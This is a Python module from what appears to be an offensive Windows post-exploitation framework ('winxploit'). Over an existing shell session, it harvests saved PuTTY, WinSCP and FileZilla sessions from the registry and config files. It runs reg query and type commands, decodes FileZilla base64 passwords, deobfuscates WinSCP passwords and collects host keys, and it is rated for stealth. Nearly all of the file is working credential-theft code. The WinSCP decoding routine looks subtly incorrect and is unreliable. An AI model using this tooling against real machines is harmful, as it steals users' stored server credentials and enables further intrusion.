"""
winxploit.modules.credential.registry.putty - PuTTY / WinSCP / FileZilla Creds
=================================================================================

Extracts saved session information from PuTTY, WinSCP, and FileZilla
stored in the Windows registry and configuration files.

**Mechanism**: PuTTY stores session configurations in the registry at
``HKCU\\Software\\SimonTatham\\PuTTY\\Sessions\\``.  Each saved session
is a subkey containing connection parameters including:

  - ``HostName``       -- Target server address
  - ``PortNumber``     -- Connection port
  - ``UserName``       -- Saved username
  - ``ProxyUsername``  -- Proxy authentication username
  - ``ProxyPassword``  -- Proxy authentication password (plaintext!)
  - ``PublicKeyFile``  -- Path to SSH private key

WinSCP stores similar data in the registry at
``HKCU\\Software\\Martin Prikryl\\WinSCP 2\\Sessions\\``.  Passwords are
obfuscated (XOR-based, trivially reversible).

FileZilla stores credentials in XML files at
``%APPDATA%\\FileZilla\\sitemanager.xml`` and ``recentservers.xml``,
with passwords base64-encoded (and optionally master-password encrypted
in newer versions).

Affected OS: All Windows versions with PuTTY/WinSCP/FileZilla installed.

MITRE ATT&CK: T1552.002 (Unsecured Credentials: Credentials in Registry)
               T1552.001 (Unsecured Credentials: Credentials in Files)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import base64
import contextlib
import re
import urllib.parse
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Registry paths
# ---------------------------------------------------------------------------

_PUTTY_SESSIONS_KEY = r"HKCU\Software\SimonTatham\PuTTY\Sessions"
_PUTTY_SSH_HOST_KEYS = r"HKCU\Software\SimonTatham\PuTTY\SshHostKeys"

_WINSCP_SESSIONS_KEY = r"HKCU\Software\Martin Prikryl\WinSCP 2\Sessions"

# PuTTY session value names of interest
_PUTTY_SESSION_VALUES = [
    "HostName",
    "PortNumber",
    "UserName",
    "Protocol",
    "ProxyHost",
    "ProxyPort",
    "ProxyUsername",
    "ProxyPassword",
    "PublicKeyFile",
    "RemoteCommand",
    "PortForwardings",
    "ProxyMethod",
    "AgentFwd",
    "WinTitle",
]

# WinSCP session value names
_WINSCP_SESSION_VALUES = [
    "HostName",
    "PortNumber",
    "UserName",
    "Password",
    "FSProtocol",
    "RemoteDirectory",
    "PublicKeyFile",
    "Tunnel",
    "TunnelHostName",
    "TunnelPortNumber",
    "TunnelUserName",
    "TunnelPassword",
]

# WinSCP password obfuscation seed
_WINSCP_MAGIC = 0xA3

# FileZilla configuration file locations (relative to %APPDATA%)
_FILEZILLA_SITEMANAGER = r"FileZilla\sitemanager.xml"
_FILEZILLA_RECENTSERVERS = r"FileZilla\recentservers.xml"
_FILEZILLA_FILEZILLA_XML = r"FileZilla\filezilla.xml"


class PuTTYModule(BaseModule):
    """Extract saved session info from PuTTY, WinSCP, and FileZilla.

    Enumerates saved sessions and extracts:

    1. **PuTTY**: Hostnames, usernames, proxy passwords, SSH private
       key paths, port forwarding configurations.

    2. **WinSCP**: Hostnames, usernames, deobfuscated passwords,
       tunnel credentials, private key paths.

    3. **FileZilla**: Server connections, usernames, base64-decoded
       passwords from sitemanager.xml and recentservers.xml.

    When ``ALL_USERS`` is enabled and the session has elevated
    privileges, the module enumerates all user registry hives
    to search for saved sessions across all local accounts.
    """

    # -- Module metadata ---------------------------------------------------

    name = "credential/registry/putty"
    description = (
        "Extract saved session credentials from PuTTY, WinSCP, "
        "and FileZilla (registry and config files)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1552/002/",
        "https://attack.mitre.org/techniques/T1552/001/",
        "https://www.chiark.greenend.org.uk/~sgtatham/putty/",
        "https://winscp.net/eng/docs/faq_password",
    ]
    mitre_attack = ["T1552.002", "T1552.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.STEALTH
    opsec_artifacts = [
        "Registry read operations (PuTTY, WinSCP keys)",
        "File reads (FileZilla XML configuration)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        """Register configurable options."""
        self.register_option(
            name="SESSION",
            description="Active session ID to the target host",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="ALL_USERS",
            description=(
                "Enumerate sessions for all user registry hives "
                "(requires elevated privileges)"
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="INCLUDE_FILEZILLA",
            description="Also check FileZilla configuration files",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="INCLUDE_HOST_KEYS",
            description="Extract PuTTY SSH host key cache",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if PuTTY, WinSCP, or FileZilla sessions exist."""
        try:
            found: list[str] = []

            # Check PuTTY
            stdout, _, rc = await self._exec(
                session,
                f'reg query "{_PUTTY_SESSIONS_KEY}" 2>nul',
            )
            if rc == 0 and stdout and "HKEY_" in stdout:
                session_count = len([
                    l for l in stdout.splitlines()
                    if l.strip().startswith("HKEY_")
                ])
                if session_count > 0:
                    found.append(f"PuTTY ({session_count} session(s))")

            # Check WinSCP
            stdout, _, rc = await self._exec(
                session,
                f'reg query "{_WINSCP_SESSIONS_KEY}" 2>nul',
            )
            if rc == 0 and stdout and "HKEY_" in stdout:
                session_count = len([
                    l for l in stdout.splitlines()
                    if l.strip().startswith("HKEY_")
                ])
                if session_count > 0:
                    found.append(f"WinSCP ({session_count} session(s))")

            # Check FileZilla
            stdout, _, rc = await self._exec(
                session,
                f'if exist "%APPDATA%\\{_FILEZILLA_SITEMANAGER}" echo FOUND',
            )
            if rc == 0 and "FOUND" in (stdout or ""):
                found.append("FileZilla")

            if found:
                return CheckResult.likely_vulnerable(
                    confidence=0.90,
                    details=(
                        f"Found saved sessions: {', '.join(found)}"
                    ),
                )

            return CheckResult.not_vulnerable(
                details="No PuTTY, WinSCP, or FileZilla sessions found",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Extract saved session credentials from all sources.

        Workflow:
            1. Enumerate PuTTY saved sessions.
            2. Enumerate WinSCP saved sessions.
            3. Parse FileZilla configuration files.
            4. Extract SSH host key cache (optional).
            5. Report all findings.

        Returns:
            ModuleResult with extracted session credentials.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {}

        output_lines.append("[*] PuTTY/WinSCP/FileZilla Session Extractor - Starting")
        output_lines.append(f"[*] Target: {session.host}")

        try:
            # Step 1: PuTTY sessions
            output_lines.append("\n[*] Enumerating PuTTY sessions...")
            putty_sessions = await self._extract_putty_sessions(
                session, output_lines,
            )
            structured["putty_sessions"] = putty_sessions

            for ps in putty_sessions:
                if ps.get("proxy_password"):
                    credentials.append(
                        CredentialInfo(
                            cred_type="plaintext",
                            domain=ps.get("hostname", "."),
                            username=ps.get("proxy_username", ""),
                            value=ps["proxy_password"],
                            source=f"PuTTY proxy creds: {ps.get('session_name', '')}",
                        )
                    )
                if ps.get("username") and ps.get("hostname"):
                    # Report connection info even without password
                    credentials.append(
                        CredentialInfo(
                            cred_type="ssh_session",
                            domain=ps.get("hostname", "."),
                            username=ps.get("username", ""),
                            value=ps.get("private_key_file", "(key-based auth)"),
                            source=f"PuTTY session: {ps.get('session_name', '')}",
                        )
                    )

            # Step 2: WinSCP sessions
            output_lines.append("\n[*] Enumerating WinSCP sessions...")
            winscp_sessions = await self._extract_winscp_sessions(
                session, output_lines,
            )
            structured["winscp_sessions"] = winscp_sessions

            for ws in winscp_sessions:
                if ws.get("password"):
                    credentials.append(
                        CredentialInfo(
                            cred_type="plaintext",
                            domain=ws.get("hostname", "."),
                            username=ws.get("username", ""),
                            value=ws["password"],
                            source=f"WinSCP session: {ws.get('session_name', '')}",
                        )
                    )
                if ws.get("tunnel_password"):
                    credentials.append(
                        CredentialInfo(
                            cred_type="plaintext",
                            domain=ws.get("tunnel_hostname", "."),
                            username=ws.get("tunnel_username", ""),
                            value=ws["tunnel_password"],
                            source=f"WinSCP tunnel: {ws.get('session_name', '')}",
                        )
                    )

            # Step 3: FileZilla
            if self.get_option("INCLUDE_FILEZILLA"):
                output_lines.append("\n[*] Checking FileZilla configuration...")
                fz_sessions = await self._extract_filezilla(
                    session, output_lines,
                )
                structured["filezilla_sessions"] = fz_sessions

                for fz in fz_sessions:
                    if fz.get("password"):
                        credentials.append(
                            CredentialInfo(
                                cred_type="plaintext",
                                domain=fz.get("host", "."),
                                username=fz.get("user", ""),
                                value=fz["password"],
                                source=f"FileZilla: {fz.get('name', '')}",
                            )
                        )

            # Step 4: SSH host keys (informational)
            if self.get_option("INCLUDE_HOST_KEYS"):
                output_lines.append(
                    "\n[*] Extracting PuTTY SSH host key cache..."
                )
                host_keys = await self._extract_host_keys(
                    session, output_lines,
                )
                structured["ssh_host_keys"] = host_keys

            # Summary
            total_sessions = (
                len(putty_sessions) + len(winscp_sessions)
                + len(structured.get("filezilla_sessions", []))
            )

            output_lines.append("")
            output_lines.append("=" * 60)
            output_lines.append("  SESSION CREDENTIAL EXTRACTION RESULTS")
            output_lines.append("=" * 60)
            output_lines.append(
                f"  PuTTY sessions:     {len(putty_sessions)}"
            )
            output_lines.append(
                f"  WinSCP sessions:    {len(winscp_sessions)}"
            )
            output_lines.append(
                f"  FileZilla sessions: "
                f"{len(structured.get('filezilla_sessions', []))}"
            )
            output_lines.append(
                f"  Total sessions:     {total_sessions}"
            )
            output_lines.append(
                f"  Credentials found:  {len(credentials)}"
            )
            output_lines.append("=" * 60)

            end_time = datetime.now(UTC)
            return ModuleResult.ok(
                output="\n".join(output_lines),
                structured_data=structured,
                credentials_found=credentials,
                mitre_techniques_used=["T1552.002", "T1552.001"],
                next_recommended=[
                    "credential/registry/vnc",
                    "credential/registry/autologon",
                ],
                start_time=start_time,
                end_time=end_time,
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Session extraction failed: {exc}",
                output="\n".join(output_lines),
            )

    async def cleanup(self, session: Any) -> bool:
        """No cleanup needed -- this module only reads registry and files."""
        return True

    # ======================================================================
    # PuTTY extraction
    # ======================================================================

    async def _extract_putty_sessions(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Extract PuTTY saved session configurations."""
        sessions: list[dict[str, str]] = []

        # List session subkeys
        stdout, _, rc = await self._exec(
            session, f'reg query "{_PUTTY_SESSIONS_KEY}" 2>nul',
        )
        if rc != 0 or not stdout:
            output_lines.append("    [-] No PuTTY sessions found")
            return sessions

        session_keys: list[str] = []
        for line in stdout.splitlines():
            line = line.strip()
            if line.startswith("HKEY_") and line != _PUTTY_SESSIONS_KEY.replace(
                "HKCU", "HKEY_CURRENT_USER"
            ):
                session_keys.append(line)

        for key_path in session_keys:
            session_name = key_path.rsplit("\\", 1)[-1]
            # URL-decode the session name (PuTTY encodes spaces as %20)
            session_name_decoded = urllib.parse.unquote(session_name)

            # Read all values for this session
            stdout_vals, _, rc = await self._exec(
                session, f'reg query "{key_path}" /s 2>nul',
            )
            if rc != 0 or not stdout_vals:
                continue

            session_data: dict[str, str] = {
                "session_name": session_name_decoded,
            }

            for value_name in _PUTTY_SESSION_VALUES:
                match = re.search(
                    rf"{re.escape(value_name)}\s+REG_\w+\s+(.*)",
                    stdout_vals,
                )
                if match:
                    val = match.group(1).strip()
                    if val and val != "0":
                        session_data[value_name.lower()] = val

            # Map to standard field names
            hostname = session_data.get("hostname", "")
            username = session_data.get("username", "")
            port = session_data.get("portnumber", "22")
            protocol = session_data.get("protocol", "ssh")

            if hostname:
                session_data["hostname"] = hostname
                session_data["username"] = username
                session_data["port"] = port
                session_data["protocol"] = protocol
                session_data["proxy_username"] = session_data.get(
                    "proxyusername", "",
                )
                session_data["proxy_password"] = session_data.get(
                    "proxypassword", "",
                )
                session_data["private_key_file"] = session_data.get(
                    "publickeyfile", "",
                )

                output_lines.append(
                    f"    [+] {session_name_decoded}: "
                    f"{protocol}://{username}@{hostname}:{port}"
                )
                if session_data.get("proxy_password"):
                    output_lines.append(
                        f"        Proxy password: {session_data['proxy_password']}"
                    )
                if session_data.get("private_key_file"):
                    output_lines.append(
                        f"        Key file: {session_data['private_key_file']}"
                    )

                sessions.append(session_data)

        return sessions

    # ======================================================================
    # WinSCP extraction
    # ======================================================================

    async def _extract_winscp_sessions(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Extract WinSCP saved session configurations."""
        sessions: list[dict[str, str]] = []

        stdout, _, rc = await self._exec(
            session, f'reg query "{_WINSCP_SESSIONS_KEY}" 2>nul',
        )
        if rc != 0 or not stdout:
            output_lines.append("    [-] No WinSCP sessions found")
            return sessions

        session_keys: list[str] = []
        for line in stdout.splitlines():
            line = line.strip()
            if line.startswith("HKEY_") and "Sessions\\" in line:
                session_keys.append(line)

        for key_path in session_keys:
            session_name = key_path.rsplit("\\", 1)[-1]
            session_name_decoded = urllib.parse.unquote(session_name)

            stdout_vals, _, rc = await self._exec(
                session, f'reg query "{key_path}" 2>nul',
            )
            if rc != 0 or not stdout_vals:
                continue

            session_data: dict[str, str] = {
                "session_name": session_name_decoded,
            }

            for value_name in _WINSCP_SESSION_VALUES:
                match = re.search(
                    rf"{re.escape(value_name)}\s+REG_\w+\s+(.*)",
                    stdout_vals,
                )
                if match:
                    val = match.group(1).strip()
                    if val and val != "0":
                        session_data[value_name.lower()] = val

            hostname = session_data.get("hostname", "")
            username = session_data.get("username", "")
            enc_password = session_data.get("password", "")

            if hostname:
                # Deobfuscate WinSCP password
                password = ""
                if enc_password:
                    password = _deobfuscate_winscp_password(
                        enc_password, hostname, username,
                    )
                    session_data["password"] = password

                # Handle tunnel credentials
                tunnel_pass = session_data.get("tunnelpassword", "")
                if tunnel_pass:
                    tunnel_host = session_data.get("tunnelhostname", "")
                    tunnel_user = session_data.get("tunnelusername", "")
                    session_data["tunnel_password"] = _deobfuscate_winscp_password(
                        tunnel_pass, tunnel_host, tunnel_user,
                    )
                    session_data["tunnel_hostname"] = tunnel_host
                    session_data["tunnel_username"] = tunnel_user

                output_lines.append(
                    f"    [+] {session_name_decoded}: "
                    f"{username}@{hostname}"
                )
                if password:
                    output_lines.append(
                        f"        Password: {password}"
                    )

                sessions.append(session_data)

        return sessions

    # ======================================================================
    # FileZilla extraction
    # ======================================================================

    async def _extract_filezilla(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Extract FileZilla saved server credentials."""
        sessions: list[dict[str, str]] = []

        for config_file in [_FILEZILLA_SITEMANAGER, _FILEZILLA_RECENTSERVERS]:
            config_path = f"%APPDATA%\\{config_file}"

            stdout, _, rc = await self._exec(
                session, f'type "{config_path}" 2>nul',
            )
            if rc != 0 or not stdout:
                continue

            output_lines.append(f"    [*] Parsing: {config_file}")
            file_sessions = self._parse_filezilla_xml(stdout, config_file)
            sessions.extend(file_sessions)

            for fs in file_sessions:
                output_lines.append(
                    f"    [+] {fs.get('name', 'unnamed')}: "
                    f"{fs.get('user', '')}@{fs.get('host', '')}:"
                    f"{fs.get('port', '21')}"
                )
                if fs.get("password"):
                    output_lines.append(
                        f"        Password: {fs['password']}"
                    )

        if not sessions:
            output_lines.append("    [-] No FileZilla sessions found")

        return sessions

    @staticmethod
    def _parse_filezilla_xml(
        content: str, source: str,
    ) -> list[dict[str, str]]:
        """Parse FileZilla XML configuration for server entries.

        Extracts ``<Server>`` elements with host, port, user, and
        base64-decoded password.
        """
        sessions: list[dict[str, str]] = []

        # Use regex-based parsing (simple XML structure)
        server_pattern = re.compile(
            r"<Server>(.*?)</Server>",
            re.DOTALL | re.IGNORECASE,
        )

        for match in server_pattern.finditer(content):
            server_xml = match.group(1)

            data: dict[str, str] = {"source": source}

            # Extract fields
            fields = {
                "Host": "host",
                "Port": "port",
                "Protocol": "protocol",
                "User": "user",
                "Pass": "password",
                "Name": "name",
                "Logontype": "logon_type",
            }

            for xml_tag, key in fields.items():
                tag_match = re.search(
                    rf"<{xml_tag}[^>]*>(.*?)</{xml_tag}>",
                    server_xml,
                    re.IGNORECASE | re.DOTALL,
                )
                if tag_match:
                    data[key] = tag_match.group(1).strip()

            # Decode base64 password
            if data.get("password"):
                encoding_match = re.search(
                    r'<Pass\s+encoding="([^"]*)"',
                    server_xml,
                    re.IGNORECASE,
                )
                encoding = ""
                if encoding_match:
                    encoding = encoding_match.group(1)

                if encoding == "base64":
                    with contextlib.suppress(Exception):
                        data["password"] = base64.b64decode(
                            data["password"],
                        ).decode("utf-8", errors="replace")

            if data.get("host"):
                sessions.append(data)

        return sessions

    # ======================================================================
    # SSH host key extraction
    # ======================================================================

    async def _extract_host_keys(
        self,
        session: Any,
        output_lines: list[str],
    ) -> list[dict[str, str]]:
        """Extract PuTTY's cached SSH host keys.

        These reveal which SSH servers have been connected to previously.
        """
        host_keys: list[dict[str, str]] = []

        stdout, _, rc = await self._exec(
            session, f'reg query "{_PUTTY_SSH_HOST_KEYS}" 2>nul',
        )
        if rc != 0 or not stdout:
            output_lines.append(
                "    [-] No PuTTY SSH host keys cached"
            )
            return host_keys

        for line in stdout.splitlines():
            line = line.strip()
            if not line or line.startswith("HKEY_"):
                continue

            # Format: rsa2@22:hostname REG_SZ 0x...
            match = re.match(
                r"(\w+)@(\d+):(\S+)\s+REG_SZ\s+(.+)", line,
            )
            if match:
                key_type = match.group(1)
                port = match.group(2)
                hostname = match.group(3)
                fingerprint = match.group(4).strip()

                host_keys.append({
                    "hostname": hostname,
                    "port": port,
                    "key_type": key_type,
                    "fingerprint": fingerprint[:40] + "...",
                })

        if host_keys:
            output_lines.append(
                f"    [+] {len(host_keys)} cached SSH host key(s):"
            )
            for hk in host_keys:
                output_lines.append(
                    f"        {hk['key_type']}@{hk['port']}:"
                    f"{hk['hostname']}"
                )

        return host_keys

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)


# ---------------------------------------------------------------------------
# WinSCP password deobfuscation
# ---------------------------------------------------------------------------


def _deobfuscate_winscp_password(
    encrypted: str, hostname: str, username: str,
) -> str:
    """Deobfuscate a WinSCP password.

    WinSCP uses a simple XOR-based obfuscation scheme:
    1. The encrypted string is a hex-encoded sequence of bytes.
    2. Each pair of hex digits represents a byte XORed with a key
       derived from the hostname and username.
    3. The first two bytes are flags and a length indicator.

    Args:
        encrypted: Hex-encoded obfuscated password string.
        hostname:  Session hostname (used in key derivation).
        username:  Session username (used in key derivation).

    Returns:
        Deobfuscated password string.
    """
    if not encrypted:
        return ""

    try:
        key = username + hostname
        values: list[int] = []

        # Convert hex pairs to integers
        for i in range(0, len(encrypted), 2):
            if i + 1 < len(encrypted):
                hex_pair = encrypted[i:i + 2]
                try:
                    values.append(int(hex_pair, 16))
                except ValueError:
                    return ""

        if len(values) < 3:
            return ""

        # WinSCP deobfuscation algorithm
        flag = values[0]
        length = values[1]

        # Remove flag and length
        values = values[2:]

        if flag == 0xFF:
            # Skip additional bytes for newer format
            del values[:length]
            length = values[0] if values else 0
            values = values[1:] if len(values) > 1 else []

        # XOR decrypt
        result_chars: list[str] = []
        for i in range(length):
            if i >= len(values):
                break
            val = values[i]
            key_char = ord(key[i % len(key)]) if key else 0
            decrypted = (val ^ _WINSCP_MAGIC ^ key_char) & 0xFF
            result_chars.append(chr(decrypted))

        return "".join(result_chars)

    except (IndexError, ValueError):
        return ""
